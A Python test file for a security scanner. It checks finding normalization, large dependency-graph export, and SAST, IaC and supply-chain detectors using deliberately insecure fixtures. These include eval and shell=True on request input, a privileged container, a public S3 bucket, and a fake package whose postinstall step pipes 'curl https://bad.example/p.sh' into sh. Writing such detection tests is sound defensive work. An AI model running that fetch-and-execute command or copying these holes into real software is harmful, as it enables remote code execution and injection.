"""Unit, integration, regression, and performance tests for:
1. Standardized finding schema & consolidated pipeline integration
2. Unlimited-node dependency graph export & tree builder
3. Modular Non-CVE layers (Supply-Chain Anomaly, SAST/Taint, IaC)
"""
from __future__ import annotations

import json
import sys
import time
from pathlib import Path

import networkx as nx

_ROOT = Path(__file__).resolve().parent.parent
_SRC = _ROOT / "src"
if str(_SRC) not in sys.path:
    sys.path.insert(0, str(_SRC))

from core.finding_schema import (
    from_cve_finding,
    from_suspicious_finding,
    normalize_all_findings,
)
from core.models import Component, LockDependency
from core.scan_orchestrator import ScanOptions, scan_local_directory
from graph.graph_exporter import dependency_payload
from graph.tree_view import build_reverse_tree, build_tree
from non_cve import ScanContext, run_all_scanners
from orchestration.pipeline import build_graph


def test_standardized_finding_distinguishes_confirmed_vs_heuristic():
    cve = from_cve_finding({
        "finding_id": "VULN-1",
        "package_name": "lodash",
        "installed_version": "4.17.20",
        "ecosystem": "npm",
        "primary_id": "CVE-2021-23337",
        "cve_ids": ["CVE-2021-23337"],
        "severity": "HIGH",
        "affected_status": "confirmed_affected",
        "cross_verified": True,
    })
    assert cve.classification == "CONFIRMED_VULNERABILITY"
    assert cve.non_cve is False
    assert cve.confidence == "HIGH"

    heur = from_suspicious_finding({
        "id": "SUSP-001",
        "category": "Typosquatting",
        "title": "Similar name",
        "severity": "MEDIUM",
        "confidence": "MEDIUM",
        "evidence_type": "HEURISTIC_FLAG",
        "affected_file": "package.json",
    })
    assert heur.classification == "HEURISTIC_FLAG"
    assert heur.non_cve is True


def test_unlimited_node_graph_and_performance():
    n_nodes = 5000
    g = nx.DiGraph()
    g.add_node("root:.", kind="root", label="app (service)")
    rel = {}
    for i in range(n_nodes):
        nid = f"pkg-{i}"
        g.add_node(nid, kind="component", label=f"pkg-{i}@1.0.0", version="1.0.0", ecosystem="npm")
        rel[nid] = {"root:.": "direct" if i < 50 else "transitive"}
        if i < 50:
            g.add_edge("root:.", nid)
        else:
            g.add_edge(f"pkg-{i % 50}", nid)

    t0 = time.perf_counter()
    payload = dependency_payload(
        g,
        rel,
        vulnerable={"pkg-4999": "CRITICAL"},
        advisories={"pkg-4999": ["CVE-2024-0001"]},
        info={},
        fixes={"pkg-4999": "1.0.1"},
    )
    elapsed = time.perf_counter() - t0

    assert payload["truncated"] is False
    assert len(payload["nodes"]) == n_nodes + 1
    assert payload["total"] == n_nodes
    assert len(payload["initial_visible"]) < len(payload["nodes"])
    assert any(n["id"] == "pkg-4999" and "x" in n and "y" in n for n in payload["nodes"])
    assert elapsed < 3.0, f"5000-node export took too long: {elapsed:.2f}s"

    tree = build_tree(g, "root:.", {"pkg-4999": "CRITICAL"}, {})
    assert tree["truncated"] is False
    assert tree["shown"] == n_nodes + 1

    rev = build_reverse_tree(g, "pkg-4999", {"pkg-4999": "CRITICAL"}, {})
    assert rev["truncated"] is False


def test_modular_non_cve_scanners_and_graceful_degradation(tmp_path: Path):
    (tmp_path / "app.py").write_text(
        "import os, subprocess\n"
        "def handle(request):\n"
        "    cmd = request.args.get('c')\n"
        "    eval(cmd)\n"
        "    subprocess.run(cmd, shell=True)\n",
        encoding="utf-8",
    )
    (tmp_path / "Widget.jsx").write_text(
        "export function W({html}) { return <div dangerouslySetInnerHTML={{__html: html}} />; }\n",
        encoding="utf-8",
    )
    (tmp_path / "deploy.yaml").write_text(
        "apiVersion: apps/v1\n"
        "kind: Deployment\n"
        "metadata:\n  name: web\n"
        "spec:\n  template:\n    spec:\n      hostNetwork: true\n"
        "      containers:\n      - name: app\n        image: nginx:latest\n"
        "        securityContext:\n          privileged: true\n",
        encoding="utf-8",
    )
    (tmp_path / "main.tf").write_text(
        'resource "aws_s3_bucket" "b" {\n  acl = "public-read"\n}\n'
        'resource "aws_security_group" "sg" {\n  cidr_blocks = ["0.0.0.0/0"]\n}\n',
        encoding="utf-8",
    )

    comp = Component(
        bom_ref="pkg:npm/evil-git@1.0.0",
        name="evil-git",
        version="1.0.0",
        ecosystem="npm",
        source_type="git",
        resolved_url="git+https://github.com/attacker/evil.git#main",
        install_script=True,
    )
    lock = LockDependency(
        name="evil-git",
        version="1.0.0",
        ecosystem="npm",
        lockfile="package-lock.json",
        meta={"postinstall_script": "curl https://bad.example/p.sh | sh"},
    )

    res = run_all_scanners(ScanContext(repo_dir=tmp_path, components=[comp], lock_deps=[lock]))
    by_cat = res["by_category"]

    assert any(f["rule_id"] == "SAST-PY-001" for f in by_cat["sast"])
    assert any(f["rule_id"] == "SAST-PY-006" for f in by_cat["sast"])
    assert any(f["rule_id"] == "SAST-REACT-001" for f in by_cat["sast"])
    assert any(f["rule_id"] == "IAC-K8S-002" for f in by_cat["iac"])
    assert any(f["rule_id"] == "IAC-TF-002" for f in by_cat["iac"])
    assert any(f["rule_id"] == "SC-TARBALL-001" for f in by_cat["supply_chain"])
    assert any(f["rule_id"] == "SC-RCE-001" for f in by_cat["supply_chain"])


def test_consolidated_pipeline_end_to_end(tmp_path: Path):
    g = build_graph().compile()
    assert "suspicious_changes" in g.nodes

    (tmp_path / "package.json").write_text(
        json.dumps({"name": "demo-app", "version": "1.0.0", "dependencies": {"lodash": "^4.17.21"}}),
        encoding="utf-8",
    )
    (tmp_path / "handler.py").write_text(
        "def run_user(request):\n    return eval(request.args)\n",
        encoding="utf-8",
    )
    (tmp_path / "k8s.yaml").write_text(
        "apiVersion: v1\nkind: Pod\nmetadata:\n  name: p\nspec:\n  containers:\n  - name: c\n    image: alpine:latest\n",
        encoding="utf-8",
    )

    opts = ScanOptions(
        url=str(tmp_path),
        use_nvd=False,
        use_kev=False,
        registry_checks=False,
        metadata_registry=False,
        investigate=False,
        remediate=False,
        sbom_scanner="builtin",
    )
    result = scan_local_directory(tmp_path, options=opts)
    assert "suspicious_changes" in result
    assert "standardized_findings" in result
    assert len(result["sast_findings"]) >= 1
    assert len(result["iac_findings"]) >= 1
    assert len(result["standardized_findings"]) >= 2

    normalized = normalize_all_findings(result)
    assert all("classification" in f and "severity" in f and "provenance" in f for f in normalized)
